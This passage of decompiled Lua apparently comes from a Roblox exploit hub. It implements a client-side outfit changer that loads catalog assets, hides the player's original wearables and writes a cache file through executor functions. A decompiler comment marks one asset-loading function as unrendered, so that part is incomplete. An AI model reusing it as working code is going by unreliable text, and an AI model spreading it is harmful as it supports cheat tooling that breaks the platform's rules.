                            w9.hidden[x13] = {basePart = true, localTransparency = x14, transparency = x13.Transparency}
                        end
                        x13.LocalTransparencyModifier = 1
                        x13.Transparency = 1
                        continue
                    end
                    if (x13:IsA("Decal") or x13:IsA("Texture")) and (w9.hidden[x13] == nil) then
                        w9.hidden[x13] = x13.Transparency
                        x13.Transparency = 1
                        continue
                    end
                    if not (((x13:IsA("ParticleEmitter") or x13:IsA("Trail")) or x13:IsA("Beam")) and (w9.hidden[x13] == nil)) then
                        continue
                    end
                    w9.hidden[x13] = {property = "Enabled", value = x13.Enabled}
                    x13.Enabled = false
                end
            end
            if c2 and (not w9.wearableConn) then
                w9.wearableConn = c1.DescendantAdded:Connect(function(d1) -- [fn_2_275_13_1]
                    if (not w9.enabled) or (not w6[w9.selected].clearOriginalWearables) then
                        return
                    end
                    if ((d1:IsA("Accessory") or d1:IsA("Accoutrement")) or d1:FindFirstAncestorWhichIsA("Accessory")) or d1:FindFirstAncestorWhichIsA("Accoutrement") then
                        task.defer(function() -- [fn_2_275_13_1_1]
                            if w9.enabled and c1.Parent then
                                w22(c1, false)
                            end
                        end)
                    end
                end)
            end
        end
        local w23 = function(c1) -- [fn_2_275_14]
            local x2, x3 = pcall(function() -- [fn_2_275_14_1]
                return w2:LoadAsset(c1)
            end)
            if x2 and x3 then
                return {x3}, "InsertService"
            end
            local x4, x5 = pcall(function() -- [fn_2_275_14_2]
                return game:GetObjects("rbxassetid://" .. c1)
            end)
            if (x4 and x5) and ((#x5) > 0) then
                return x5, "GetObjects"
            end
            local t6 = nil
            local t7 = tostring((x3 or x5) or "unknown loading error")
            --[[ VM op 111 could not be rendered (loop with operand-dependent bounds that are not constant); operands 6 1 7 0 0 ]]
        end
        local w24 = {}
        local w25 = function(c1) -- [fn_2_275_15]
            if w24[c1] then
                return w24[c1]
            end
            local x2 = w23(c1)
            if x2 then
                local x3 = nil
                for x7, x8 in ipairs(x2) do
                    local x9 = {x8}
                    for x13, x14 in ipairs(x8:GetDescendants()) do
                        table.insert(x9, x14)
                    end
                    for x13, x14 in ipairs(x9) do
                        if not (x14:IsA("Decal") or x14:IsA("Texture")) then
                            continue
                        end
                        x3 = x14.Texture
                        if x3 and (x3 ~= "") then
                            break
                        end
                    end
                    pcall(function() -- [fn_2_275_15_1]
                        x8:Destroy()
                    end)
                    if not (x3 and (x3 ~= "")) then
                        continue
                    end
                    break
                end
                if x3 and (x3 ~= "") then
                    w24[c1] = x3
                    return x3
                end
            end
            return "rbxassetid://" .. tostring(c1)
        end
        local w26 = function(c1, c2) -- [fn_2_275_16]
            local x3 = c1:FindFirstChild("Head")
            if not x3 then
                return false
            end
            local x4 = x3:FindFirstChild("face") or x3:FindFirstChildWhichIsA("Decal")
            if x4 and (not x4:IsA("Decal")) then
                x4 = nil
            end
            if x4 then
                if w9.hidden[x4] == nil then
                    w9.hidden[x4] = {properties = {Texture = x4.Texture, Transparency = x4.Transparency}}
                end
            else
                x4 = Instance.new("Decal")
                x4.Name = "face"
                x4.Face = Enum.NormalId.Front
                x4:SetAttribute("VX7LocalOnly", true)
                x4.Parent = x3
                table.insert(w9.visuals, x4)
            end
            x4.Texture = w25(c2)
            x4.Transparency = 0
            return true
        end
        local w27 = function(c1, c2) -- [fn_2_275_17]
            pcall(w26, c1, c2)
            for x6, x7 in ipairs({0.2, 0.8}) do
                task.delay(x7, function() -- [fn_2_275_17_1]
                    local y1 = w6[w9.selected]
                    if ((w9.enabled and (w5.Character == c1)) and y1) and (y1.face == c2) then
                        pcall(w26, c1, c2)
                    end
                end)
            end
        end
        local w28 = function(c1, c2) -- [fn_2_275_18]
            for x6, x7 in ipairs(c1:GetDescendants()) do
                if not ((x7:IsA("Attachment") and (x7.Name == c2)) and (not x7:FindFirstAncestorWhichIsA("Accessory"))) then
                    continue
                end
                return x7
            end
        end
        local w29 = function(c1) -- [fn_2_275_19]
            local x2 = c1:GetDescendants()
            if c1:IsA("BasePart") then
                table.insert(x2, c1)
            end
            for x6, x7 in ipairs(x2) do
                if x7:IsA("LuaSourceContainer") then
                    x7:Destroy()
                    continue
                end
                if x7:IsA("BasePart") then
                    x7.Anchored = false
                    x7.CanCollide = false
                    x7.CanTouch = false
                    x7.CanQuery = false
                    x7.Massless = true
                    x7.CastShadow = false
                    continue
                end
                if not (x7:IsA("JointInstance") and (x7.Name == "AccessoryWeld")) then
                    continue
                end
                x7:Destroy()
            end
        end
        local w30 = function(c1, c2) -- [fn_2_275_20]
            local x3 = Instance.new("WeldConstraint")
            x3.Name = "VX7LocalVisualWeld"
            x3.Part0 = c2
            x3.Part1 = c1
            x3.Parent = c1
        end
        local w31 = function(c1, c2) -- [fn_2_275_21]
            local x3 = 0
            for x7, x8 in ipairs(w9.visuals) do
                if not (x8:IsA("Accessory")) then
                    continue
                end
                local x9 = x8:FindFirstChild("Handle") or x8:FindFirstChildWhichIsA("BasePart", true)
                if x9 then
                    for x13, x14 in ipairs(x9:GetChildren()) do
                        if not (x14:IsA("Attachment") and (x14.Name == c2)) then
                            continue
                        end
                        x3 = x3 + 1
                        break
                    end
                end
            end
            return x3
        end
        local w32 = function(c1, c2, c3, c4) -- [fn_2_275_22]
            local x5 = c1:FindFirstChild("Handle") or c1:FindFirstChildWhichIsA("BasePart", true)
            if not x5 then
                return false
            end
            w29(c1)
            c1.Name = "VX7_LocalOutfit_" .. tostring(c4)
            c1:SetAttribute("VX7AssetId", c4)
            c1:SetAttribute("VX7LocalOnly", true)
            local x6 = w6[w9.selected]
            local x7 = (x6 and x6.accessorySlots) and x6.accessorySlots[c4]
            if x7 then
                pcall(function() -- [fn_2_275_22_1]
                    c1.AccessoryType = x7
                end)
            end
            c1.Parent = c2
            local x8 = nil
            for x12, x13 in ipairs(x5:GetChildren()) do
                if not (x13:IsA("Attachment") and w28(c2, x13.Name)) then
                    continue
                end
                x8 = x13
                break
            end
            local x9 = x8 and w28(c2, x8.Name)
            local x10 = x9 and x9.Parent
            if (x9 and x10) and x10:IsA("BasePart") then
                x5.CFrame = x9.WorldCFrame * x8.CFrame:Inverse()
                local x11 = w31(c2, x8.Name)
                if x11 > 0 then
                    x5.CFrame = x5.CFrame * CFrame.new(0, x11 * 0.15, 0)
                end
            else
                x10 = (c2:FindFirstChild("LowerTorso") or c2:FindFirstChild("Torso")) or c3
                if not x10 then
                    c1:Destroy()
                    return false
                end
                x5.CFrame = c3.CFrame
            end
            w30(x5, x10)
            table.insert(w9.visuals, c1)
            return true
        end
        local w33 = function(c1, c2, c3, c4, c5, c6) -- [fn_2_275_23]
            local x7 = c1:Clone()
            w29(x7)
            x7.Name = "VX7_LocalOutfit_" .. tostring(c4)
            x7:SetAttribute("VX7AssetId", c4)
            x7.Parent = c2
            local x8 = {}
            if x7:IsA("BasePart") then
                table.insert(x8, x7)
            end
            for x12, x13 in ipairs(x7:GetDescendants()) do
                if not (x13:IsA("BasePart")) then
                    continue
                end
                table.insert(x8, x13)
            end
            if (#x8) == 0 then
                x7:Destroy()
                return false
            end
            local x9 = c6 or c3
            if c5 then
                for x13, x14 in ipairs(x8) do
                    if not (x14:IsA("MeshPart")) then
                        continue
                    end
                    pcall(function() -- [fn_2_275_23_1]
                        x14.TextureID = "rbxassetid://" .. tostring(c5)
                    end)
                end
            end
            local x10 = (x7:IsA("Model") and x7:GetPivot()) or x8[1].CFrame
            for x14, x15 in ipairs(x8) do
                local x16 = x10:ToObjectSpace(x15.CFrame)
                x15.CFrame = x9.CFrame * x16
                w30(x15, x9)
            end
            table.insert(w9.visuals, x7)
            return true
        end
        local w34 = function(c1, c2, c3) -- [fn_2_275_24]
            local x4 = {}
            if (c1:IsA("Shirt") or c1:IsA("Pants")) or c1:IsA("ShirtGraphic") then
                table.insert(x4, c1)
            end
            for x8, x9 in ipairs(c1:GetDescendants()) do
                if not ((x9:IsA("Shirt") or x9:IsA("Pants")) or x9:IsA("ShirtGraphic")) then
                    continue
                end
                table.insert(x4, x9)
            end
            local x5 = 0
            for x9, x10 in ipairs(x4) do
                for x14, x15 in ipairs(c2:GetChildren()) do
                    if not ((x15.ClassName == x10.ClassName) and (not x15:GetAttribute("VX7LocalOnly"))) then
                        continue
                    end
                    local x16 = ((x15:IsA("Shirt") and "ShirtTemplate") or (x15:IsA("Pants") and "PantsTemplate")) or "Graphic"
                    w9.hidden[x15] = {property = x16, value = x15[x16]}
                    x15[x16] = ""
                end
                local x11 = x10:Clone()
                x11.Name = "VX7_LocalClothing_" .. tostring(c3)
                x11:SetAttribute("VX7AssetId", c3)
                x11:SetAttribute("VX7LocalOnly", true)
                x11.Parent = c2
                table.insert(w9.visuals, x11)
                x5 = x5 + 1
            end
            return x5
        end
        local w35 = function(c1, c2, c3, c4) -- [fn_2_275_25]
            local x5 = Instance.new("Model")
            x5.Name = "VX7_LocalBody_" .. tostring(c3)
            x5:SetAttribute("VX7AssetId", c3)
            x5:SetAttribute("VX7LocalOnly", true)
            x5.Parent = c2
            local x6 = c1:FindFirstChildOfClass("BodyColors")
            local x7 = {Head = "HeadColor", UpperTorso = "TorsoColor", LowerTorso = "TorsoColor", Torso = "TorsoColor", LeftUpperArm = "LeftArmColor", LeftLowerArm = "LeftArmColor", LeftHand = "LeftArmColor", ["Left Arm"] = "LeftArmColor", RightUpperArm = "RightArmColor", RightLowerArm = "RightArmColor", RightHand = "RightArmColor", ["Right Arm"] = "RightArmColor", LeftUpperLeg = "LeftLegColor", LeftLowerLeg = "LeftLegColor", LeftFoot = "LeftLegColor", ["Left Leg"] = "LeftLegColor", RightUpperLeg = "RightLegColor", RightLowerLeg = "RightLegColor", RightFoot = "RightLegColor", ["Right Leg"] = "RightLegColor"}
            local x8 = 0
            local x9 = {}
            if c1:IsA("BasePart") then
                table.insert(x9, c1)
            end
            for x13, x14 in ipairs(c1:GetDescendants()) do
                if not (x14:IsA("BasePart") and (not x14:FindFirstAncestorWhichIsA("Accessory"))) then
                    continue
                end
                table.insert(x9, x14)
            end
            for x13, x14 in ipairs(x9) do
                local x15 = x14.Name
                if not (w7[x15]) then
                    continue
                end
                local x16 = c2:FindFirstChild(x15)
                if not x16 then
                    local x17 = w8[x15]
                    if x17 then
                        x16 = c2:FindFirstChild(x17)
                    end
                end
                if x16 and x16:IsA("BasePart") then
                    local x17 = x14:Clone()
                    for x21, x22 in ipairs(x17:GetDescendants()) do
                        if not ((x22:IsA("JointInstance") or x22:IsA("Constraint")) or x22:IsA("LuaSourceContainer")) then
                            continue
                        end
                        x22:Destroy()
                    end
                    w29(x17)
                    x17.Name = x14.Name
                    if x17:IsA("MeshPart") and c4 then
                        pcall(function() -- [fn_2_275_25_1]
                            x17.TextureID = "rbxassetid://" .. tostring(c4)
                        end)
                    end
                    if x6 and x7[x14.Name] then
                        pcall(function() -- [fn_2_275_25_2]
                            x17.Color = x6[x7[x14.Name]].Color
                        end)
                    end
                    x17.CFrame = x16.CFrame
                    x17.Parent = x5
                    w30(x17, x16)
                    x8 = x8 + 1
                end
            end
            if x8 == 0 then
                x5:Destroy()
                return 0
            end
            table.insert(w9.visuals, x5)
            return x8
        end
        local w36 = {}
        local w37 = "RivalHubAvatarAssets.json"
        pcall(function() -- [fn_2_275_26]
            if (isfile and readfile) and isfile(w37) then
                local x1 = w4:JSONDecode(readfile(w37))
                if type(x1) == "table" then
                    for x5, x6 in pairs(x1) do
                        local x7 = tonumber(x5)
                        local x8 = tonumber(x6)
                        if not (x7 and x8) then
                            continue
                        end
                        w36[x7] = x8
                    end
                end
            end
        end)
        local w38 = false
        local w39 = function() -- [fn_2_275_27]
            if w38 or (not writefile) then
                return
            end
            w38 = true
            task.delay(0.4, function() -- [fn_2_275_27_1]
                w38 = false
                pcall(function() -- [fn_2_275_27_1_1]
                    local z1 = {}
                    for z5, z6 in pairs(w36) do
                        z1[tostring(z5)] = z6
                    end
                    writefile(w37, w4:JSONEncode(z1))
                end)
            end)
        end
        local w40 = {[17] = "Head", [27] = "Torso", [28] = "RightArm", [29] = "LeftArm", [30] = "LeftLeg", [31] = "RightLeg", [79] = "Head"}
        local w41 = {[17] = {"Head"}, [79] = {"Head"}, [27] = {"UpperTorso", "Torso"}, [28] = {"RightUpperArm", "Right Arm"}, [29] = {"LeftUpperArm", "Left Arm"}, [30] = {"LeftUpperLeg", "Left Leg"}, [31] = {"RightUpperLeg", "Right Leg"}}
        local w42 = {[8] = Enum.AccessoryType.Hat, [41] = Enum.AccessoryType.Hair, [42] = Enum.AccessoryType.Face, [43] = Enum.AccessoryType.Neck, [44] = Enum.AccessoryType.Shoulder, [45] = Enum.AccessoryType.Front, [46] = Enum.AccessoryType.Back, [47] = Enum.AccessoryType.Waist, [64] = Enum.AccessoryType.TShirt, [65] = Enum.AccessoryType.Shirt, [66] = Enum.AccessoryType.Pants, [67] = Enum.AccessoryType.Jacket, [68] = Enum.AccessoryType.Sweater, [69] = Enum.AccessoryType.Shorts, [70] = Enum.AccessoryType.LeftShoe, [71] = Enum.AccessoryType.RightShoe, [72] = Enum.AccessoryType.DressSkirt, [76] = Enum.AccessoryType.Eyebrow, [77] = Enum.AccessoryType.Eyelash}
        local w43 = function(c1) -- [fn_2_275_28]
            if w36[c1] then
                return w36[c1]
            end
            local x2, x3 = pcall(w3.GetProductInfo, w3, c1, Enum.InfoType.Asset)
            if (x2 and x3) and x3.AssetTypeId then
                w36[c1] = x3.AssetTypeId
                w39()
                return x3.AssetTypeId
            end
        end
        local w44 = {"BackAccessory", "FaceAccessory", "FrontAccessory", "HairAccessory", "HatAccessory", "NeckAccessory", "ShouldersAccessory", "WaistAccessory", "TShirtAccessory", "ShirtAccessory", "PantsAccessory", "JacketAccessory", "SweaterAccessory", "ShortsAccessory", "DressSkirtAccessory", "EyebrowAccessory", "EyelashAccessory"}
        local w45 = function(c1, c2) -- [fn_2_275_29]
            local x3 = c1.outfitId
            local x4 = nil
            if x3 then
                local x5, x6 = pcall(w1.GetHumanoidDescriptionFromOutfitId, w1, x3)
                if (not x5) or (not x6) then
                    return nil
                end
                x4 = x6
                if ((not c1.items) and (not c1.face)) and (not c1.head) then
                    return x6
                end
            end
            local x5 = x4 or w9.originalDescription
            if not x5 then
                local x6, x7 = pcall(function() -- [fn_2_275_29_1]
                    return c2:GetAppliedDescription()
                end)
                if (not x6) or (not x7) then
                    return nil
                end
                x5 = x7
            end
            local x6 = x5:Clone()
            if x4 then
                x4:Destroy()
            end
            if not x3 then
                x6.Shirt = 0
                x6.Pants = 0
                x6.GraphicTShirt = 0
                for x10, x11 in ipairs(w44) do
                    pcall(function() -- [fn_2_275_29_2]
                        x6[x11] = ""
                    end)
                end
                pcall(function() -- [fn_2_275_29_3]
                    x6:SetAccessories({}, true)
                end)
            end
            local x7 = {}
            if x3 then
                pcall(function() -- [fn_2_275_29_4]
                    x7 = x6:GetAccessories(true)
                end)
            end
            local x8 = {}
            for x12, x13 in ipairs(c1.bodyItems or {}) do
                table.insert(x8, x13)
            end
            for x12, x13 in ipairs(c1.items or {}) do
                table.insert(x8, x13)
            end
            for x12, x13 in ipairs(x8) do
                local x14 = w43(x13)
                if not x14 then
                    x6:Destroy()
                    return nil
                end
                local x15 = w40[x14]
                local x16 = w42[x14]
                if x15 then
                    x6[x15] = x13
                    continue
                end
                if x14 == 11 then
                    x6.Shirt = x13
                    continue
                end
                if x14 == 12 then
                    x6.Pants = x13
                    continue
                end
                if x14 == 1 then
                    x6.GraphicTShirt = x13
                    continue
                end
                if x14 == 18 then
                    x6.Face = x13
                    continue
                end
                if x16 then
                    local x17 = {AssetId = x13, AccessoryType = x16, Order = (#x7) + 1}
                    if (x14 >= 64) and (x14 <= 72) then
                        x17.IsLayered = true
                        x17.Puffiness = c1.layeredPuffiness or 0
                    end
                    table.insert(x7, x17)
                    continue
                end
                x6:Destroy()
                return nil
            end
            if c1.face then
                local x9 = w43(c1.face)
                local x10 = x9 and w40[x9]
                local x11 = x9 and w42[x9]
                if c1.faceMode == "decal" then
                    if x9 == 18 then
                        x6.Face = c1.face
                    end
                elseif x10 then
                    x6[x10] = c1.face
                elseif x11 then
                    table.insert(x7, {AssetId = c1.face, AccessoryType = x11, Order = (#x7) + 1})
                elseif x9 == 18 then
                    x6.Face = c1.face
                end
            end
            if c1.head then
                x6.Head = c1.head
            end
            for x12, x13 in pairs(c1.scales or {}) do
                pcall(function() -- [fn_2_275_29_5]
                    x6[x12] = x13
                end)
            end
            if c1.skinColor then
                for x12, x13 in ipairs({"HeadColor", "LeftArmColor", "RightArmColor", "LeftLegColor", "RightLegColor", "TorsoColor"}) do
                    x6[x13] = c1.skinColor
                end
            end
            if (#x7) > 0 then
                local x9 = pcall(function() -- [fn_2_275_29_6]
                    x6:SetAccessories(x7, true)
                end)
                if not x9 then
                    x6:Destroy()
                    return nil
                end
            end
            return x6
        end
        local w46 = nil
        local w47 = function(c1, c2) -- [fn_2_275_30]
            if (not w46) or (not w46.Parent) then
                return
            end
            w46.Text = c1
            w46.TextColor3 = (c2 and v12) or v11
        end
        local w48 = function() -- [fn_2_275_31]
            local x1, x2, x3 = w10()
            if ((not x1) or (not x2)) or (not x3) then
                w47("Character not found", false)
                return false
            end
            if (w9.descriptionCharacter ~= x1) or (not w9.originalDescription) then
                w9.descriptionCharacter = x1
                w9.originalDescription = nil
                local x4, x5 = pcall(function() -- [fn_2_275_31_1]
                    return x2:GetAppliedDescription()
                end)
                if x4 and x5 then
                    w9.originalDescription = x5:Clone()
                end
            end
            w15()
            w47("Loading local visual...", false)
            local x4 = w6[w9.selected]
            local x5 = x4.id or x4.outfitId
            w9.skipDescriptionRestore = x4.preserveRig == true
            if x4.forceBodyParts or x4.localOnly then
                w47("Local visual only (no rig change)...", false)
            end
            if (((x4.bodyItems or x4.items) or x4.outfitId) and (not x4.forceBodyParts)) and (not x4.localOnly) then
                w47((x4.outfitId and "Loading complete outfit...") or "Applying outfit and complexion...", false)
                local x6 = w45(x4, x2)
                if x6 then
                    local x7 = x1:FindFirstChild("Head")
                    local x8 = x2.Health
                    w9.savedWalkSpeed = x2.WalkSpeed
                    w9.savedJumpPower = x2.JumpPower
                    local x9 = x3.CFrame
                    local x10 = x3.AssemblyLinearVelocity
                    local x11 = pcall(function() -- [fn_2_275_31_2]
                        x2:ApplyDescription(x6)
                    end)
                    if not x11 then
                        x11 = pcall(function() -- [fn_2_275_31_3]
                            x2:ApplyDescriptionReset(x6)
                        end)
                    end
                    x6:Destroy()
                    if x11 then
                        local x12 = x1:FindFirstChildOfClass("Humanoid")
                        local x13 = x1:FindFirstChild("HumanoidRootPart")
                        if x12 and (x8 > 0) then
                            x12.Health = math.min(x8, x12.MaxHealth)
                        end
                        if x13 then
                            x13.CFrame = x9
                            x13.AssemblyLinearVelocity = x10
                            x13.AssemblyAngularVelocity = Vector3.zero
                        end
                        if x4.face then
                            local x14 = w43(x4.face)
                            if ((x4.faceMode == "decal") or (not x14)) or (x14 == 18) then
                                w27(x1, x4.face)
                            end
                        end
                        w9.enabled = true
                        w14(x1)
                        w13(x1, x4)
                        if x4.hideLeftLeg then
                            w20(x1)
                        end
                        if x4.hideRightLeg then
                            w21(x1)
                        end
                        if x4.head and (x1:FindFirstChild("Head") == x7) then
                            w18(x1)
                        end
                        w47(x4.label .. " applied", true)
                        return true
                    end
                end
                w47("Native apply failed; using visual fallback...", false)
            end
            local x6 = {}
            for x10, x11 in ipairs(x4.items or {}) do
                table.insert(x6, x11)
            end
            if x4.head then
                table.insert(x6, x4.head)
            end
            if (((#x6) == 0) and x5) and (not x4.outfitId) then
                table.insert(x6, x5)
            end
            local x7 = x4.face and w43(x4.face)
            local x8 = ((x4.faceMode ~= "decal") and x7) and (w42[x7] ~= nil)
            if x8 then
                table.insert(x6, x4.face)
            end
            local x9, x10 = 0, 0
            local x11 = nil
            x10 = x10 + (((x4.face and (not x8)) and 1) or 0)
            for x15, x16 in ipairs(x6) do
                local x17, x18 = w23(x16)
                if x17 then
                    for x22, x23 in ipairs(x17) do
                        local x24 = false
                        local x25 = false
                        local x26 = {}
                        if (x23:IsA("Shirt") or x23:IsA("Pants")) or x23:IsA("ShirtGraphic") then
                            table.insert(x26, x23)
                        end
                        for x30, x31 in ipairs(x23:GetDescendants()) do
                            if not ((x31:IsA("Shirt") or x31:IsA("Pants")) or x31:IsA("ShirtGraphic")) then
                                continue
                            end
                            table.insert(x26, x31)
                        end
                        local x27 = {}
                        if x23:IsA("Accessory") then
                            table.insert(x27, x23)
                        else
                            for x31, x32 in ipairs(x23:GetDescendants()) do
                                if not (x32:IsA("Accessory")) then
                                    continue
                                end
                                table.insert(x27, x32:Clone())
                            end
                        end
                        local x28 = w43(x16)
                        local x29 = (x28 ~= nil) and (w40[x28] ~= nil)
                        local x30 = 0
                        local x31 = (not x23:IsA("Accessory")) and (((x4.hideOriginal or x4.hideOriginalHead) or (x16 == x4.head)) or (x4.forceBodyParts and x29))
                        if x31 then
                            local x32 = {}
                            if x23:IsA("BasePart") then
                                table.insert(x32, x23)
                            end
                            for x36, x37 in ipairs(x23:GetDescendants()) do
                                if not (x37:IsA("BasePart") and (not x37:FindFirstAncestorWhichIsA("Accessory"))) then
                                    continue
                                end
                                table.insert(x32, x37)
                            end
                            for x36, x37 in ipairs(x32) do
                                if not (w7[x37.Name] or w8[x37.Name]) then
                                    continue
                                end
                                x30 = x30 + 1
                            end
                        end
                        x10 = ((x10 + (#x26)) + (#x27)) + x30
                        if (((#x27) == 0) and ((#x26) == 0)) and (x30 == 0) then
                            x10 = x10 + 1
                        end
                        if (#x26) > 0 then
                            local x32, x33 = pcall(w34, x23, x1, x16)
                            if (x32 and x33) and (x33 > 0) then
                                x9 = x9 + x33
                                x24 = true
                            end
                        end
                        if x31 and (x30 > 0) then
                            local x32, x33 = pcall(w35, x23, x1, x16, x4.headTexture)
                            if (x32 and x33) and (x33 > 0) then
                                x9 = x9 + x33
                                x24 = true
                                x25 = true
                            end
                        end
                        for x35, x36 in ipairs(x27) do
                            local x37, x38 = pcall(w32, x36, x1, x3, x16)
                            if x37 and x38 then
                                x9 = x9 + 1
                                x24 = true
                                continue
                            end
                            pcall(function() -- [fn_2_275_31_4]
                                x36:Destroy()
                            end)
                        end
                        if (((not x24) and (not x25)) and ((#x27) == 0)) and ((#x26) == 0) then
                            local x32 = x1:FindFirstChild("Head")
                            local x33 = x3
                            if x16 == x4.head then
                                x33 = x32
                            elseif x29 then
                                local x34 = w41[x28]
                                if x34 then
                                    for x38, x39 in ipairs(x34) do
                                        local x40 = x1:FindFirstChild(x39)
                                        if not (x40 and x40:IsA("BasePart")) then
                                            continue
                                        end
                                        x33 = x40
                                        break
                                    end
                                end
                            end
                            local x34, x35 = pcall(w33, x23, x1, x3, x16, x4.headTexture, x33)
                            if x34 and x35 then
                                x9 = x9 + 1
                            end
                        end
                        if not ((x23.Parent == nil) and (not table.find(w9.visuals, x23))) then
                            continue
                        end
                        pcall(function() -- [fn_2_275_31_5]
                            x23:Destroy()
                        end)
                    end
                    continue
                end
                x11 = x18
            end
            local x12 = false
            if x4.face and (not x8) then
                local x13, x14 = pcall(w26, x1, x4.face)
                x12 = x13 and (x14 == true)
            end
            local x13 = false
            if x4.headless then
                w13(x1, x4)
                x13 = true
            end
            local x14 = false
            if x4.hideLeftLeg then
                w20(x1)
                x14 = true
            end
            if x4.hideRightLeg then
                w21(x1)
                x14 = true
            end
            local x15 = x10
            local x16 = x9 + ((x12 and 1) or 0)
            w9.enabled = (((x9 > 0) or x12) or x13) or x14
            if w9.enabled then
                if x4.preserveRig and (x4.hideLeftLeg or x4.hideRightLeg) then
                    w13(x1, x4)
                end
                if x4.hideOriginal then
                    w17(x1)
                end
                if x4.hideOriginalHead then
                    w18(x1)
                end
                if x4.head then
                    w18(x1)
                end
                if x4.clearOriginalWearables then
                    w22(x1, true)
                end
                w47(string.format("%s fallback - %d/%d items", x4.label, x16, x15), x16 == x15)
            else
                w47("Could not attach outfit - " .. tostring(x11 or "no 3D parts"), false)
            end
            return w9.enabled
        end
        local w49 = function() -- [fn_2_275_32]
            local x1 = w9.originalDescription
            local x2 = w5.Character
            local x3 = x2 and x2:FindFirstChildOfClass("Humanoid")
            if ((x1 and x3) and (x2 == w9.descriptionCharacter)) and (not w9.skipDescriptionRestore) then
                local x4 = x1:Clone()
                local x5 = pcall(function() -- [fn_2_275_32_1]
                    x3:ApplyDescription(x4)
                end)
                if not x5 then
                    pcall(function() -- [fn_2_275_32_2]
                        x3:ApplyDescriptionReset(x4)
                    end)
                end
                x4:Destroy()
            end
            if w9.originalDescription then
                w9.originalDescription:Destroy()
            end
            w9.originalDescription = nil
            w9.descriptionCharacter = nil
            w9.skipDescriptionRestore = false
        end
        local w50 = function() -- [fn_2_275_33]
            w9.enabled = false
            w15()
            w49()
            w47("Local visual removed", true)
        end
        return {outfits = w6, setStatusLabel = function(c1) -- [fn_2_275_34]
            w46 = c1
        end, apply = function(c1) -- [fn_2_275_35]
            w9.selected = math.clamp(math.floor(tonumber(c1) or 1), 1, #w6)
            local g512_1 = w48
            return g512_1()
        end, remove = w50, cleanup = function() -- [fn_2_275_36]
            w9.enabled = false
            w15()
            w49()
        end}
    end)()
    local v73, v74, v75 = 68, 20, 24
    local v76 = Instance.new("Frame")
    v76.Name = "OutfitPanel"
    v76.Size = UDim2.new(1, 0, 0, (44 + (5 * v75)) + 4)
    v76.BackgroundColor3 = v6
    v76.BorderSizePixel = 0
    v76.LayoutOrder = 4
    v76.Parent = v45
    local v77 = Instance.new("UICorner", v76)
    v77.CornerRadius = UDim.new(0, 10)
    local v78 = Instance.new("UIStroke", v76)
    v78.Color = v8
    v78.Thickness = 1.5
    local v79 = Instance.new("TextLabel")
    v79.BackgroundTransparency = 1
    v79.Position = UDim2.new(0, 8, 0, 4)
    v79.Size = UDim2.new(0, 100, 0, 16)
    v79.Text = "OUTFIT"
    v79.Font = Enum.Font.GothamBold
    v79.TextSize = 11
    v79.TextColor3 = v12
    v79.TextXAlignment = Enum.TextXAlignment.Left
    v79.Parent = v76
    local v80 = Instance.new("TextLabel")
    v80.BackgroundTransparency = 1
    v80.Position = UDim2.new(0, 8, 0, 22)
    v80.Size = UDim2.new(1, -16, 0, 14)
    v80.Text = "Pick a skin"
    v80.Font = Enum.Font.Gotham
    v80.TextSize = 9
    v80.TextColor3 = v11
    v80.TextXAlignment = Enum.TextXAlignment.Left
    v80.TextTruncate = Enum.TextTruncate.AtEnd
    v80.Parent = v76
    v72.setStatusLabel(v80)
    local v81 = nil
    local v82 = {}
    local v83 = function(b1, b2) -- [fn_2_276]
        b1.BackgroundColor3 = (b2 and v9) or v5
        b1.TextColor3 = (b2 and v10) or v11
        local w3 = b1:FindFirstChildOfClass("UIStroke")
        if w3 then
            w3.Color = (b2 and v8) or v7
        end
    end
    local v84 = function() -- [fn_2_277]
        for w4, w5 in pairs(v82) do
            v83(w5, v81 == w4)
        end
    end
    local v85 = false
    local v86 = function(b1) -- [fn_2_278]
        if v85 then
            return
        end
        v85 = true
        v81 = b1
        v84()
        task.spawn(function() -- [fn_2_278_1]
            pcall(function() -- [fn_2_278_1_1]
                v72.apply(b1)
            end)
            v85 = false
        end)
    end
    for v90, v91 in ipairs(v72.outfits) do
        local v92 = (v90 - 1) % 2
        local v93 = math.floor((v90 - 1) / 2)
        local v94 = v53(v76, UDim2.new(0, 6 + (v92 * (v73 + 6)), 0, 40 + (v93 * v75)), UDim2.new(0, v73, 0, v74), v91.label, false)
        v94.TextSize = 9
        v82[v90] = v94
        v94.MouseButton1Click:Connect(function() -- [fn_2_279]
            v86(v90)
        end)
    end
    local v87 = (#v72.outfits) + 1
    local v88 = (v87 - 1) % 2
    local v89 = math.floor((v87 - 1) / 2)
    local v90 = v53(v76, UDim2.new(0, 6 + (v88 * (v73 + 6)), 0, 40 + (v89 * v75)), UDim2.new(0, v73, 0, v74), "REMOVE", false)
    v90.TextSize = 9
    v90.MouseButton1Click:Connect(function() -- [fn_2_280]
        v81 = nil
        v84()
        pcall(v72.remove)
    end)
    v3.CharacterAdded:Connect(function() -- [fn_2_281]
        if not v81 then
            return
        end
        task.wait(1.5)
        if v81 then
            pcall(function() -- [fn_2_281_1]
                v72.apply(v81)
            end)
        end
    end)
    v46.Outfit = {get = function() -- [fn_2_282]
        return v81 ~= nil
    end, set = function(b1) -- [fn_2_283]
        if not b1 then
            v81 = nil
            v84()
            pcall(v72.remove)
        end
    end}
    v45 = v44.MAIN
    v45 = v44.VISUALS
    local v72 = game:GetService("RunService")
    local v73 = {Zombie = {idle1 = "rbxassetid://616158929", idle2 = "rbxassetid://616160636", walk = "rbxassetid://616168032", run = "rbxassetid://616163682", jump = "rbxassetid://616161997", fall = "rbxassetid://616157476", climb = "rbxassetid://616156119", swim = "rbxassetid://616165109", swimidle = "rbxassetid://616166655"}, Ninja = {idle1 = "rbxassetid://656117400", idle2 = "rbxassetid://656117400", walk = "rbxassetid://656121766", run = "rbxassetid://656118852", jump = "rbxassetid://656117878", fall = "rbxassetid://656115606", climb = "rbxassetid://656114359", swim = "rbxassetid://656117400", swimidle = "rbxassetid://656117400"}, Knight = {idle1 = "rbxassetid://657595757", idle2 = "rbxassetid://657595757", walk = "rbxassetid://657552124", run = "rbxassetid://657564596", jump = "rbxassetid://658409194", fall = "rbxassetid://657600338", climb = "rbxassetid://658360781", swim = "rbxassetid://657595757", swimidle = "rbxassetid://657595757"}, Elder = {idle1 = "rbxassetid://845397899", idle2 = "rbxassetid://845397899", walk = "rbxassetid://845403856", run = "rbxassetid://845386501", jump = "rbxassetid://845398858", fall = "rbxassetid://845397673", climb = "rbxassetid://845392038", swim = "rbxassetid://845397899", swimidle = "rbxassetid://845397899"}, Levitate = {idle1 = "rbxassetid://616006778", idle2 = "rbxassetid://616006778", walk = "rbxassetid://616013216", run = 